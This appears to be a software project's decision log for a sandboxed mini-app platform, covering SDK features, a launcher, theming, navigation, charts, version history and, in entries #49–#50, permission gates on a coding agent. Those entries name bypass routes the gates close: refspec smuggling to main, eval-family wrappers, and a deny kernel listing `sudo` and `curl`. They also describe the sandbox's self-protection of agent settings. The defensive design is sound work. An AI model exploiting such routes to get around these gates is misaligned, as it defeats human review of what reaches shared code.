**Effects — userspace, no bridge (D1/D2):** `vc-sdk` exports `delay(ms): Promise<void>` (one-shot sequencing) and `interval(cb, ms, { running })` (a React **hook** — auto-cleanup on unmount falls out of the hook contract, so the §5.5 "interval without cleanup" leak class is deleted *by construction*, not detected; `running:false` pauses without teardown). Both are wrapped web `setTimeout`/`setInterval` inside the iframe: **no syscall frame, no capability, no gate**. `setTimeout` is deliberately NOT stripped (#35 — strip capabilities, not time; React's scheduler and the marshaller need it). Realm-teardown cancellation is **structural** (iframe recreation, carry-forward #5 destroys the timer queue) — **no SDK-level cancel registry was built** (D2); the property is *proven* by a runtime-owner invariant (pending), not trusted.

**Cues — syscalls #2/#3, one `cues` capability (D3/D4/D7):** `cues.haptic(kind)` + `cues.sound(name)` ride the **same** one-way `__whimSyscall` transport as storage (nothing stronger — constraint #2). Closed token sets, single source `src/host/bridge/contract.ts` — haptic `tap|double|heavy`, sound `tick|chime|alarm`; the host owns token→pattern/tone, so the bundle expresses **no** raw pattern/duration/asset (tokens-not-values). Off-set tokens get the gate's `invalid_params` with a hint that **enumerates the valid set** (§8.1 self-repair). Fire-and-forget + at-most-once: the sysret is `{}` posted as soon as the cue triggers (no completion/duration/device-state — cues add zero sensing surface), and the dispatcher's existing dedup means a retried frame **replays without re-firing** (no double-buzz).

**The #41 readiness test PASSED (D5):** haptics + sound landed as **two registry rows + two SDK stubs + the contract types + the registry factory's `cueBackend` option — and *nothing else***. `dispatcher.ts`/`gate.ts`/`registry.ts`/`launch.ts` untouched; `src/runtime/web/` + `build/assemble.mjs` untouched (no D9 red flag); CSP/sandbox/allowlist unchanged (#35/#37). The §5.6 abstraction held: capability #N+1 really is one row + one stub. Cue rows bind to an injected `CueBackend` interface (RN-free) so `bridge/` stays loadable under Node; the RN implementation lives host-side (`src/host/cue-backend.ts`: `Vibration` + the D6 audio module), injected via `createDefaultRegistry({ cueBackend })`.

**Audio backend (D6) — the minimal dep was *none*:** an in-repo ~40-line Kotlin TurboModule (`WhimTone`) wrapping `android.media.ToneGenerator`, codegen spec at `src/native/NativeWhimTone.ts` + `codegenConfig` in package.json. **Codegen generated `NativeWhimToneSpec` and the Kotlin compiled + installed clean — the named fallback (`react-native-sound`) was NOT needed.** `android.permission.VIBRATE` added (a normal install-time permission). The token→tone table lives in Kotlin; the contract never sees it (sound design can change behind the tokens).

**Verification:**

- **`npm run bridge:test` — 91 checks** (was 63): the new **§G** section drives cues against a recording-fake `CueBackend` — append-only registry, `undeclared_capability` denial (backend never invoked), `invalid_params` with token-listing hints, one-invocation-per-valid-cue resolving `{}`, **dedup-no-double-buzz**, stale-generation drop, and a **missing-backend → structured `handler_error`** (never an unshaped throw). Blocking CI.
- **Effects in headless Chromium** (`effects-desktop-check.mjs`, the fast filter — not the never-regress suite): E1 a running `interval` ticks with **zero syscall frames**, E2 `delay` sequences (~121 ms for 120), E3 unmount cancels, E4 `running:false` pauses then resumes. All hold.
- **Retained suites untouched:** `npm run invariants` green (7 isolation checks + the non-vacuous broken-CSP negative control); `npm run lint` adds no new errors (the 37 pre-existing are all in untouched `src/runtime/web/` eval-probes).
- **On-device — EMULATOR acceptance DONE** (Pixel_9_Pro_XL arm64, RN 0.85.3 / Hermes / new arch, offline release): pour-over delivered through the normal path, **`interval` countdown ticked at 1 Hz through the 30 s Bloom stage**, the **get-ready beat and a stage-transition cue fired** (`syscalls: 8 · last: cues.sound → ok`; no native cue errors in logcat), **pause froze the countdown** (`running:false`), and **containment held `CONTAINED ✓ 42/42`** throughout (the "42/42" the design names is this on-device probe fraction). The Kotlin TurboModule + codegen compiled and the APK installed. **Pending:** (a) the *felt* buzz/tone on **real hardware** (the emulator verifies the full software path SDK→syscall→gate→`Vibration`/`ToneGenerator` but can't show the physical sensation — the design's stated device policy); (b) the **two runtime-owner invariants** (INV-TIMER, INV-CUEGATE) — authored in a separate session per §16.4; English statements handed off in the change's `test-spec.md §3b`.

**Deviations / notes, on the record:**

1. **Cues are a `cues.{haptic,sound}` facade**, not top-level `haptic`/`sound` exports (the proposal's loose phrasing) — matches D8's `cues.haptic('double')` call syntax and mirrors `storage`. Counts as the "2 cues" in the budget.
2. **`interval`-as-hook keeps the spec-fixed name with a scoped `eslint-disable react-hooks/rules-of-hooks`** (design D1's accepted tension), rather than renaming to `useInterval` — the agent-facing vocabulary #1 fixed wins; aliasing stays additive if hook-rule tooling ever becomes load-bearing.
3. **Missing-backend surfaces as `handler_error`** (the dispatcher's existing generic shaping of a thrown `Error`), NOT a new `BridgeErrorKind` — keeps the dispatcher untouched (the #41 review rule) while still being structured + non-leaky.
4. **`interval` opts kept minimal `{ running }`** — `immediate` wasn't needed by the fixture; additive later (the design open question, resolved by "implement only what it uses").
5. **SDK surface: 14 runtime value exports** after this change (added `delay`, `interval`, `cues`) — far under #1's ~42 ceiling.

**Not in this change (unchanged from the proposal):** notifications / background execution / schedules (Tier 2 — the "fires while closed" pour-over variant), media/volume APIs, arbitrary sounds or vibration patterns (closed token sets only), animation/motion (post-v1), runtime permission prompts (the gate's hook stays pass-through; the seam exists), and any widening of CSP / sandbox attributes / module allowlist (locked #35/#37).

---

## I. v1 product shell

### 43b. `launcher-shell` built — the product shell over the contained runtime; back navigation as task 1 `[BUILT — desktop gates green; on-device acceptance (task 7.2) PENDING — roadmap change #5, consumes #39/#40/#41, realizes #42's back-nav + first-run resolutions]` `[renumbered from a duplicate #43 (effects-and-cues keeps 43), 2026-07-07]`

**Decided / built:** the host stops being a probe screen and becomes a **product**: a persistent home grid of installed mini-apps, full-screen launch over the existing one-WebView-one-realm loop, Android-system-back + a floating affordance as exits, fork + delete, and first-run seeding. The probe screen survives as a `__DEV__`-only surface (`DevProbeScreen`) — it is the standing containment/bridge harness, not legacy UI. Implemented on branch `launcher-shell` off `dev/v1`.

**D1 — record store = a thin MMKV index over version-store-held bundles.** `src/host/launcher/app-index.ts` holds the small synchronous list (one `InstalledApp` record per app + an ordered id list + a seed marker) behind the same `KVBackend` seam the version store uses (`react-native-mmkv` on device, `MapKVBackend` in Node). The bundle SOURCE is never in the index — launching reads it from the version store's active snapshot (D3), so every install/seed/fork is a tagged snapshot from generation #1 and #6 has history the day it lands.

**D2 — one launcher entry == one store appId; fork = store fork + a new entry on a new lineage.** `src/host/launcher/store-access.ts` is the **only sanctioned `VersionStore` path** (the ledger contract note — #6 reads through it, never raw). It carries the two-id model: an original install's launcher id IS its store appId; a **fork** carries an explicit `storeId` (the shared repo) + its own `lineageId`. Load-bearing (D8): the runtime ENGINE appId is always the launcher id, so a fork gets its **own** user data even sharing a repo. Lineage discipline switches only on an actual change (an in-memory per-repo lineage cache; `fork()`'s HEAD-switch is accounted for). **Delete** drops the index entry + the per-app SQLite db, and — only when the repo is no longer referenced (refcount over the index) — calls the new store `remove(appId)`. A surviving sibling fork keeps the repo.

**D3 — bundle delivery by source, iframe contract untouched.** `__whimControl.reinject` gained a `bundleSource` option: the OUTER trusted page delivers the host-supplied source through the **byte-identical** channel-(b) path it uses for baked bundles (`{__whimDeliver:true, bundle:src}` after iframe recreation). The host side JSON-escapes once + size-guards (`src/host/launcher/deliver.ts`, 512 KiB ceiling). **Zero** CSP / sandbox / module-allowlist / iframe-loader changes (review rule held — the diff is confined to the outer orchestration script). A standalone desktop verify (`deliver-by-source.desktop.mjs`, NOT in `invariants/`) proves a fixture delivered by source over an EMPTY baked map renders + contains identically to its baked twin.

**D4 — the nav-depth seam (the #3↔#5 contract) + the guaranteed-exit invariant.** Declared in `src/host/bridge/contract.ts` (`NavDepthFrame`/`NavBackFrame`, added to `classifyFrame` as control-family; the anchor #3 implements against) with the iframe-side TODO anchor in `src/runtime/web/loader.js`. SDK→host nav-depth is a deliberately **unauthenticated hint** (F4: the bundle could forge depth by really calling `nav.push()`, so authentication buys nothing) — the outer page source-verifies + stamps the generation (the same #41 D3 fence). The exit decision is a **pure state machine** (`src/host/launcher/back-policy.ts`, TDD'd under Node): depth-0 → immediate exit; depth>0 → forward one `nav-back`, then a single unhandled-press window (**400 ms**, tunable) arms a double-back escape; a genuine late decrease disarms it (cooperation not punished); inflated/stale claims buy nothing. In #5 depth is always 0 (no SDK nav yet) → back exits at root.

**D5 — floating affordance:** a host-layer RN overlay (`FloatingExit.tsx`), draggable with edge-snap (the answer to §10's overlap risk), auto-dimming after idle, restoring on touch, tap → exit. Host-rendered, unreachable from the realm — the third leg of guaranteed-exit.

**D6 — host structure:** `WebViewHost.tsx`'s realm loop extracted **verbatim** into `useMiniAppHost` + `MiniAppView` (so the cap-intruder lesson — always bind a realm + dispatcher — is preserved by construction); the probe UI became `DevProbeScreen`; a plain-state `LauncherRoot` switches home / mini-app / dev-probe (no nav library). `App.tsx` defaults to `LauncherRoot`; the version-store/storage/bridge probe flips remain. `WebViewHost.tsx` removed.

**D7 — first-run seeding:** `build/build.mjs` now emits `src/runtime/generated/app-bundles.ts` (fixture name → IIFE source) so the RN side can seed. `seedFirstRun` installs tip-splitter + water-counter as example-labeled, snapshot-backed records; a single MMKV seed marker makes it idempotent and keeps deleted examples deleted.

**Verification (D8):**

- **`npm run launcher:test`** — **433 checks**, 0 failed (back-policy state machine incl. the double-back escape + generation fencing; app-index CRUD/ordering/restart-survival/seed-marker; store-access fork mapping/independent evolution/lineage discipline/own-engine-appId/delete-refcount; seed idempotence + deleted-stay-deleted; the product-verbs guard). Wired into the blocking CI alongside storage/bridge.
- **`npm run vstore:test`** — **52 checks** (gains `remove(appId)`: zero-keys-after on the KV backend, prefix-scoped, idempotent, no git leak).
- **Retained suites untouched:** `npm run invariants` still **42/42** (7 scenarios, negative control flags the broken CSP); `storage:test` **131**; `bridge:test` **63**. `tsc --noEmit` clean; lint adds **zero** new errors over baseline.
- **On-device acceptance (task 7.2): NOT YET RUN** — the authoritative pass per the #39/#40/#41 precedent is the offline release APK walk in `src/host/launcher/test/acceptance.spec.md` (seed → launch water-counter by source → syscalls + persistence → system back exits → fork runs independently → delete leaves no residue → containment 42/42). This entry is updated to `[BUILT + ACCEPTED]` once that run is recorded.

**Not in this change:** the prompt/generation screen (#7 — the "make your first app" CTA is a labeled placeholder), history UX (#6), the SDK `useNavigation`/`useRoute` (#3 — #5 ships the host half + the seam), any server talk (#8+), and any widening of the CSP / sandbox / module allowlist (locked #35/#37; the diff held the line).

### 44. `useRef` joins the SDK hook surface `[SHIPPED 2026-07-01 — fix-loop disposition B4, human-approved 36a6a5c; entry recorded 2026-07-02 per critic finding]`

**Decided:** `vc-sdk` re-exports `useRef` alongside `useState`/`useEffect` (`src/sdk/index.tsx`). The B4 fix (pour-over-timer "ghost restart") needed an async-live readable cancellation token: a coroutine that has already begun awaiting must be able to observe a cancellation set *after* it started, which a `useState` value cannot do (it freezes at the value it had when the closure was created). The fix-worker correctly refused two bad-practice workarounds (module-scope mutable state; setState-updater contortions) and class-B-stopped; the export was approved by the user as a deliberate public-surface expansion.

**Why it's containment-neutral (the test any future hook must pass):** `useRef` is a pure fiber-memory cell — a stable mutable `{current}` box with NO ambient authority: no network/storage/native reach, nothing the three containment legs (#35) govern. It widens what a mini-app can *remember*, not what it can *reach*. The full rationale lives as a comment at the export site in `src/sdk/index.tsx`.

**Boundary restated:** the SDK exposes React hooks case-by-case — each addition needs (a) the no-ambient-authority test above and (b) a concrete Tier-0 corpus need, recorded here. `useMemo`/`useCallback`/`useReducer` stay OUT until a corpus app demands them (they remain listed as candidates in `docs/sdk-gap.md` §5). This supersedes the "`useState`, `useEffect` only" line in `docs/sdk-gap.md` §1 (a dated snapshot, annotated in place).

### 45. `sdk-design-system` built — the themeable token contract, the component kit, and user theme customization `[BUILT 2026-07-02 — roadmap change #3 plus launcher theming; owner waived the #44 corpus-need rule for this change, recorded in the proposal]`

- **Theme is inert data riding the existing init frame.** A `WhimTheme` (semantic color roles, shape, dark flag) travels as an optional field on `__whimHostInit`; `loader.js` installs it frozen as `globalThis.__WHIM_THEME__` before mount, and `tokens.ts` sanitizes it field-by-field (hex-pattern colors, enumerated shape) with hard fallback to the default theme. No new message kinds, no CSP/resolver/bridge change; a bundle mutating the global only mis-themes itself. Rejected: a theme syscall (capability creep for inert data), CSS variables (no stylesheet exists), baking the theme into bundles (breaks snapshot immutability + byte-identical delivery, #43b D7).
- **Semantic roles stay the contract; themes swap values.** `ColorToken` grew exactly `positive` + `warning`; every pre-existing snapshot themes for free because it already speaks tokens (#13 upheld).
- **Customization = 6 curated presets + two knobs** (10 curated accent *pairs* so contrast is a curation property, not runtime math; 3 corner shapes scaling the radius tokens). One `src/sdk/theme.ts` (pure data + pure functions) serves both the iframe SDK and the RN launcher — the shell derives its palette from the same resolved theme (`shellPalette`), so there is no second color table.
- **Component kit shipped** (`controls.tsx` / `surfaces.tsx` behind the same `vc-sdk` barrel): TextInput, Switch, Checkbox, Slider, SegmentedControl, Card, Divider, Badge, ProgressBar, List/ListItem, Spacer, EmptyState, Modal, Grid; Button variants/disabled; Text align; Row align/justify. ~35 exports, under the #42 ceiling. Native-control styling leans on `accent-color` (pseudo-elements are unreachable from inline styles) — device look-check pending like #43b's task 7.2.
- **The gallery fixture is the corpus app** (`fixtures/style-gallery.app.tsx`, seeded example #3 via SEED_VERSION 2): exercises every export, anchors knip, and is the manual-QA surface.
- Launcher settings (preset cards, accent swatches, corner pills) persist a `ThemePref` under `whim.theme:v1` in the existing launcher MMKV backend; changes apply live and ride into the next app launch.

### 46. `sdk-navigation` lands recovered roadmap #3 as a stable `nav` object with no v1 params `[BUILT 2026-07-13 — host seam from #43b consumed; desktop acceptance pending final change gate]`

**Scope recovered:** roadmap change #3 now supplies mini-app-owned screen navigation: a declared `initial` screen, a closed `screens` map, stack pushes through `nav.navigate('LiteralScreen')`, and one-level pops through `nav.back()`. The SDK root emits depth hints over the already reserved #43b seam so Android system back can pop the mini-app stack before the launcher exits. This adds no host capability or containment surface; iframe recreation still destroys the entire stack.

**Stable object, not a hook:** `nav` is a module-scope object because navigation is an event-handler action, not render-derived state. This spelling works directly in `Button` handlers and gives the static screen-graph pass one exact, literal-target row to recognize. A hook would add lifecycle/call-site constraints without supplying useful state and would make generated code and static analysis less direct.

**No params in v1:** `navigate` accepts only a declared screen name. Route params, route-reading hooks, deep links, replace/reset operations, and nested navigators remain out. The Tier-0 corpus only needs screen changes, while omitting params avoids a second type/schema/serialization contract before a concrete app demonstrates the need.

**Verification correction (2026-07-13, append-only):** The heading's "desktop acceptance pending final change gate" marker is superseded. Production Chromium acceptance passed List → Detail → production `navBack` → List, with generation-stamped depth hints 0 → 1 → 0 at generation 1 and zero page errors. The durable loader-only bootstrap passed its normal case and missing, invalid, and undeletable fail-closed variants. Final `scripts/gate-full.sh` and the whole-change reviewer both passed. Android System WebView acceptance remains pending.

### 47. `sdk-charts` built — one `Chart` component covers bar, line, and calendar-heatmap `[BUILT — roadmap change #4, corpus need recorded in `docs/sdk-gap.md`/`docs/app-corpus.md` per #44's corpus-need rule]`

**Decided / built:** `vc-sdk` gains exactly one new value export, `Chart` (`src/sdk/charts.tsx`), covering the corpus's three chart shapes (`docs/app-corpus.md`'s spending-tracker bar/line and habit-tracker calendar heatmap) with a single `kind: 'bar' | 'line' | 'heatmap'` discriminant rather than three separate components — the same "one export, many kinds" shape `sdk-navigation` (#46) used for `nav`. Pure display: no bridge traffic, no new hooks, no interactive marks, so it composes under `capabilities: []`. Geometry (scaling, bucketing, calendar day math) lives in a pure sibling module (`src/sdk/chart-geometry.ts`) that `charts.tsx` never reimplements, only feeds resolved theme colors into.

**Containment-neutral by the same test #44 established:** every color derives from the active theme's existing roles through `color(tone)` (no new color token, #13 upheld) — a light→dark theme switch recolors with no app-side handling. Rendering is inline SVG/DOM under the locked CSP (no canvas, no external resources); the component reads no wall clock (`Date.now()`/`new Date()` never appear — the heatmap anchors to the latest date present in its own `data`). Empty `data` renders a fixed-height reserved frame with a `"No data yet"` placeholder rather than collapsing or throwing.

**Corpus anchor:** the style-gallery fixture (`fixtures/style-gallery.app.tsx`, `capabilities: []`) now has a Charts section demonstrating all three kinds with seeded demo data plus one empty-data example, so the shape is exercised without a real corpus app existing yet.

**Not in this change:** legend/axis-label chrome beyond the bar axis labels, tooltips/interactive hover marks, animation, and any chart shape beyond bar/line/heatmap — deferred until a concrete corpus app demonstrates the need, per #44's case-by-case rule.

### 48. `version-history-ux` built — prompts-as-history, restore-before-prompt, and roll-forward `[BUILT — desktop gates green; on-device acceptance (task 5.2) PENDING — roadmap change #6, consumes #43b's `StoreAccess`]`

**Decided / built:** the launcher gains a per-app History screen: each row is one of the user's own prompts (rendered through the D4 envelope below), tap-to-restore, named pins, fork-from-any-point, and lazy schema-diff annotations.

**D1 — a history row restores the state BEFORE its prompt.** Row *i* (the prompt that produced snapshot Sᵢ) restores to Sᵢ₋₁ — Claude-Code-rewind semantics: "undo the change I just asked for," not "redo it." The install row (S₀) has no predecessor and renders with no restore affordance. Restore is instant, backed by the store's non-destructive `rollback`, with a screen-local undo toast (~5 s) that calls `rollback` back to the pre-restore active id — there is no store-level undo concept, only screen state.

**D2 — new store verb `timeline(appId, {limit?}): Promise<Snapshot[]>`.** Additive: enumerates every snap tag, keeps the ones on the active lineage's line (ancestors AND tag-reachable descendants of the current tip, via the existing `isSameLine` predicate), orders newest-first by commit timestamp, caps at `historyLimit` — same shape as `history()`, but survives a rollback (later snapshots stay listed as roll-forward targets instead of falling off HEAD's ancestry). The History screen uses `timeline()` for roll-forward on the primary lineage.

**F1, on the record (a limitation, not silently patched):** `timeline`/`isSameLine` are pure DAG-ancestry with no lineage stamp on commits — for an **un-diverged fork** (zero snapshots of its own since the fork point, so its tip literally IS the shared fork point), `timeline()` can over-include the ORIGINAL lineage's later descendants as if they were the fork's own roll-forward targets. Self-heals once the fork takes any snapshot of its own. The UI guards this today as an interim measure: **fork entries always list via `history()`** (a strict backward ancestor walk — provably safe, never a sibling lineage's snapshot, in every case including forks), while only the primary/original lineage uses `timeline()`. The lineage-correct fix (per-snapshot lineage stamping, or a per-lineage reflog, plus rollback re-gating) is **deferred to `linked-apps-data-model`** (roadmap change adjacent to #6); this UI guard is retired once that lands.

**D4 — prompt envelope `{v: 1, text: string}`, for #7/#11 to conform to.** Lives launcher-local (`src/host/launcher/prompt-envelope.ts`), NOT in `contract/` (the RN app must not grow a workspace import — the `guard:metro` seam). `parsePromptEnvelope(raw: string): {text: string}` strict-parses JSON with `v === 1` and a string `text`; any mismatch (invalid JSON, wrong `v`, missing/non-string `text`, non-object) falls back to `{text: raw}`, never throws. Defined ahead of its writers: `prompt-flow-ux` (#7) and `generation-loop` (#11) surface this shape in `@whim/contract` later and must conform to it; a wrong guess today only degrades to showing raw text, never breakage.

**Verification:** `npm run vstore:test` green (adds the `timeline` scenarios: descendants after rollback, other lineages excluded, cap respected, shape parity with `history`, empty/unborn repo). `npm run launcher:test` green (adds the `StoreAccess` history-surface wrappers, the envelope parser, the History screen's behavioral suite including an explicit F1-repro case, and the product-verbs guard over the new copy). No storage-engine, CSP, sandbox, or existing-verb changes — purely additive per the design's migration plan.

**Not in this change:** rewind-then-new-prompt behavior, linked/shared databases, DB clone, cursor pagination, visual code diffing, and the F1 data-model fix — all deferred to `linked-apps-data-model` or a later change. On-device acceptance (task 5.2) is attended/human-run and updates this entry's status tag once recorded.

### 49. `automate-closure` — server-side `main` protection is the human gate; closure runs orchestrator-executed on the attended host `[BUILT — desktop gates green; first SUPERVISED closure run (task 7.2) PENDING]`

**Decided / built:** the closure phase (push → draft PR → SonarCloud iteration → git-cleanup → merge) stops being *human-executed* and becomes *orchestrator-executed on the attended host*. The human's involvement collapses to ONE act — reviewing and merging the ready-for-review PR on GitHub. Capabilities `compound-command-policy` + `sonar-issue-ingestion` added; `staging-integration-lane` re-anchored.

**D1 — a GitHub ruleset on `main` replaces the per-push `ask` as the human gate.** One-time human setup: a branch ruleset (require PR before merging, block force-push, restrict deletion, require status checks). It is server-side and agents cannot edit it, so it is strictly stronger than any local hook for "nothing lands on `main` without a human." With it in place, `bash-policy.sh` **auto-allows** main-thread pushes of non-`main` refs (incl. `git push --force-with-lease origin integration/<id>`); the documented "ask-never-allow for remote writes" invariant (§8) is **amended, not violated** — its purpose (a human ratifies everything reaching the shared remote's *protected* state) is re-anchored to the ruleset + the PR merge click. Any push naming `main`/`dev/v1` (incl. refspec smuggling `integration/x:main`) stays denied for ALL callers as local belt-and-braces; subagent push denial stays unconditional; `gh pr merge` denied for all (the merge is the human's click, never a local command). Tier-1 relaxed, main-thread only: `git fetch origin` + `git pull --ff-only origin main` (ancestor check / teardown). *Rejected:* keeping the per-push `ask` — with server-side protection the taps guard nothing the ruleset doesn't, and they force attendance at machine-paced moments.

**D2 — compositional unrolling with a worst-segment verdict, in a Node parser helper.** A compound joined by top-level `&&`/`||`/`;`/`|` is unrolled by `.claude/hooks/unroll-command.mjs` and each segment evaluated against the existing per-command policy (the hook re-invokes itself per segment, guarded by `WHIM_BASH_POLICY_SEGMENT` — one verdict source, zero regex-in-shell drift); the compound's verdict is the worst segment (deny > ask > none > allow). Command substitution (`$()`, backticks), expansion, eval-family wrappers (`bash -c`, `eval`, `xargs`, `env`), assignment prefixes, process substitution, and anything the strict tokenizer doesn't fully understand are **never unrolled** — they fall closed to the pre-existing prompt, never to allow. The raw-string deny kernel (`sudo`, `curl`, `main`-naming pushes, …) is checked BEFORE parsing, so no parser bug can resurrect it; `>`/`>>` redirect targets are extracted as pseudo-writes and denied against the protected-path list. *Rejected:* regex-splitting in the shell hook (quoting makes it wrong in both directions; a wrong split in the allow direction is a bypass) and a full bash-AST dependency (weight; the conservative tokenizer covers the closure command shapes and everything else keeps current behavior).

**D3 — sandbox carve-outs via `excludedCommands` (this sandbox has no network-allowlist key).** The closure remote commands (`git push`/`fetch`/`pull`, `gh`, `node scripts/sonar-pr-issues.mjs`, `node scripts/ruleset-probe.mjs`) are run on the bare host so they get egress + the git/gh credential path — the verified defect was an *approved* push failing because it ran inside the deny-egress sandbox with no route to github.com. The hook still gates *which* of these may run, so unsandboxing them widens nothing. `SONAR_TOKEN` is scoped to the sonar script (envVars-deny inside the sandbox + script exclusion outside); `GITHUB_TOKEN`/`GH_TOKEN` stay denied to sandboxed commands. (The exact excluded-vs-envVars-deny interaction is verified at the first supervised run — a failure there is loud, since the ingestion auth-visibility guard hard-fails.)

**D4 — closure is one orchestrator-executed pipeline; draft→ready is the review signal.** `apply.md` step 12: ruleset probe (`scripts/ruleset-probe.mjs`, fail-closed) → push → `gh pr create --draft` → poll `gh pr checks` (bounded, parkable) → on red: ingest via `scripts/sonar-pr-issues.mjs` → nested `/fix-loop` on the staging branch → re-push → cleanup → orchestrator force-push-with-lease → wait for re-analysis green → ancestor check → `gh pr ready` + notify → the human's merge click → teardown. The GitHub check-run side is used only as poll trigger + verdict; the issue LIST always comes from the Sonar API. Standalone `/fix-loop` reuses the same sequence. *Rejected:* orchestrator merges via `gh pr merge` after a chat approval — the PR review UI is where the human already is, the merge button is the natural signature, and denying `gh pr merge` keeps "agent merges into `main`" impossible locally as well as server-side.

**D5 — git-cleanup executes its own ref-move + force-push, behind the same gate.** The lane's safety was never the human's typing — it is the pinned `TARGET_TREE`/`TARGET_SHA` identity check, the `backup/pre-cleanup-<id>` ref, and `--force-with-lease`. On `CLEANUP GATE PASS` the orchestrator now applies the ref move and force-push itself. New standing grouping rule: Sonar-fix commits are folded into the semantic commits they touch — none survive standalone (the tip tree is unchanged, so folding never alters content).

**D6 — Sonar ingestion via a Web API script, not MCP, not GitHub annotations.** `scripts/sonar-pr-issues.mjs` fetches `api/issues/search` (paged, `resolved=false`, `pullRequest=<n>`) + `api/qualitygates/project_status` with `Authorization: Bearer $SONAR_TOKEN`, emitting fix-loop-format findings + a machine-readable verdict (exit 0 green/warn · 10 red · 3 auth-fail). **Auth-visibility guard is mandatory:** `api/issues/search` returns HTTP 200/`total:0` for an invisible project, so a bad token masquerades as a green gate; the script hits `api/components/show` first (honestly 404s when unauthorized) and hard-fails before trusting any empty result. The script is NOT gate-protected — the server-side quality gate on the PR is the enforcement, so tampering only wastes a round. *Rejected:* the official SonarQube MCP server (Docker dependency in closure, ~25 tools of standing context; fine for ad-hoc interactive use) and GitHub check-run annotations as the issue source (structurally lossy: new-code-only, 50-annotation cap, no rule/issue keys).

**Verification:** `bash-policy` suite 38 cases (branch-push allow, main-push deny all callers, subagent deny, compound composition, Tier-1 relaxation, gh vocabulary), `compound unroller` suite 43 cases (per-connector composition, quoted connectors as one segment, every refused construct, deny-kernel-before-parse, redirect pseudo-write, refspec smuggling, negative control), `sonar ingestion` suite 10 cases (mocked HTTP: pagination-to-exhaustion, the 200/total:0 masquerade, findings shape, clean/red gate) — all wired into `scripts/gate.sh`; fast gate green. `gate-full` on the change tip.

**Not in this change:** unattended (headless/container) closure — the devcontainer egress boundary is untouched; closure runs on the attended host. The first supervised end-to-end closure run (task 7.2, human present but executing nothing; divergences filed as findings) is PENDING and updates this entry's status tag once recorded — it also serves as the staging-lane acceptance run (§9).

### 50. The sandbox's `.claude/**` denial is architectural and permanent; the harness must assert its own preconditions `[BUILT — openspec: harden-gate-preconditions; supersedes #49 D3's carve-out claim]`

**Context.** A closure run surfaced six instances of one defect class in a single session, four of them reporting a *partial success as success*. The decisive one: `scripts/fixloop.sh gatefull` runs `git checkout --detach <branch>` into the primary tree; sandboxed, that checkout cannot write under `.claude/**`, prints `error: unable to unlink old '<path>': Permission denied` per file — **and still exits 0**. `fixloop.sh` sent that stderr to `/dev/null`, so a tree made of two different commits reached `gate.sh`, whose tamper tripwire compared it against `GATE_BASE` and — correctly, for the tree it was handed — reported a verification-config mismatch. The operator had to disprove a *tamper accusation* to discover a failed checkout. The symptom named the wrong cause.

**D1 — `sandbox.excludedCommands` is inert here; #49 D3 is superseded.** Decision #49 D3 recorded that the closure remote commands and the Chromium suites "are run on the bare host" via `excludedCommands`. A four-run probe (2026-07-26, `openspec/changes/harden-gate-preconditions/research.md`) **refuted** this: no entry took effect, for filesystem or for network, and invocation form (`./` prefix, bare path, leading `cd`) was not the variable. A second, independent command family (`gh`, network) was likewise not exempted. The declared list documents *intent*; it must not be planned around. Every previously-green run of those commands depended on an explicit per-command override or the container, not on the list.

**D2 — the `.claude/**` write denial is architectural, so no configuration could ever have fixed this.** Claude Code documents that the sandbox denies writes to its `settings.json` at every scope precisely so a sandboxed command cannot widen its own policy; that denial is not governed by `excludedCommands` and survives `sandbox.filesystem.disabled: true`. Measured here, it covers `.claude/hooks`, `.claude/commands`, `.claude/agents` — which is *inferred*, since the docs name only `settings.json`. Why the `gh` **network** exclusion also failed is **unresolved**: filesystem-independent, so the built-in guard cannot explain it. These three epistemic statuses are kept apart deliberately — flattening them into one confident claim is exactly what produced the false documentation being corrected here. The root collision: **this repo versions its control plane inside `.claude/`**, the one path the sandbox reserves as untouchable configuration, so checking out any branch that changes the harness is sandbox-incompatible **by construction and permanently** — attended explicit override or devcontainer, not pending a fix.

**D3 — assert in the caller, not in the tripwire.** `gate.sh` diffs the working tree against `GATE_BASE` and has no way to know a checkout just happened, so it cannot distinguish "human edited protected config" from "checkout half-applied" — both present as a config diff. `gatefull` *does* know. The tripwire stays single-meaning; the assertion goes where the context exists. *Rejected:* teaching the tripwire to classify the mismatch — it would have to infer intent from state it does not have, which is how the misleading message arose.

**D4 — a partial success is never reported as success (standing rule).** Any harness step that makes a multi-file or multi-step state change verifies the change landed before reporting success or handing off, and never inherits an underlying tool's verdict when that tool can succeed partially. `git checkout` is the worked example. Applied: `gatefull` asserts it runs in the primary tree, that the target is related to `INTEGRATION_BRANCH`, and that the checkout fully applied; it preserves the checkout's stderr; and it judges the restore by tree content and HEAD rather than by git's exit status (the old `FAILED TO RESTORE` fired on a tree that had in fact restored — a warning that cries wolf is worse than none, because this one is serious when real).

**D5 — `die` inside a command substitution cannot terminate the parent.** Found by the red check, and worse than the defect the change set out to fix: `base_of` called `die` but every call site invokes it as `base="$(base_of "$b")"`, so an unrelated branch produced an **empty** base and the run continued to report `FULL GATE PASSED ... (base )` — a confident verdict against no baseline at all. `integrity`, the harness's own tamper detector, shared the hole. `base_of` now returns non-zero and prints nothing; all four call sites check the status.

**D6 — test the message, not the exit code.** Every failure here already exited non-zero (or zero, when worse). The bug was a *correct refusal for a wrongly-stated reason*, so a suite asserting only on exit status would have passed against the buggy behaviour and locked the defect in. `scripts/test/fixloop-preflight.test.sh` asserts on failure-message content, with a negative control (#28 discipline) proving a valid run still passes and reaches the gate. The half-applied checkout is reproduced through git's own mechanism — a read-only parent directory — not by simulating a sandbox, which is a property of the invoking harness and not reproducible from inside a test. Because `root` bypasses directory permissions the suite *proves* its barrier bit and fails loudly if it did not, rather than skipping.

**D7 — the cleanup lane prints a command valid for its own topology.** `git-cleanup-check.sh` printed `git checkout <target> && git reset --hard <lane>` unconditionally; under the staging lane the target is always checked out in a run worktree, where git rejects that ("already used by worktree") — so it failed 100% of the time it was followed literally. It now resolves the target's worktree and prints the `git -C <worktree> reset --hard <lane>` form. The suite **executes** the printed command in both topologies: the defect was text that had never been run, and a grep-only test would have reproduced it.

**Verification:** `fixloop preflight` suite, 30 assertions, wired into `scripts/gate.sh`; observed RED (11 failures) against the unfixed scripts before any fix, with the observed messages recorded in the change's `progress.md`; negative controls green throughout. Fast gate + `gate-full.sh` on the change tip.

**Deferred, with a kill criterion:** relocating the versioned harness sources out of `.claude/` (e.g. `harness/hooks/`, `harness/commands/`, with `.claude/` holding thin pointers) would make the harness sandbox-compatible outright rather than requiring an override forever, and subsumes the lane-worktree special case. Not adopted blind — `.claude/` is where Claude Code itself discovers hooks/commands/agents, and symlink resolution there is unverified. Timeboxed spike.

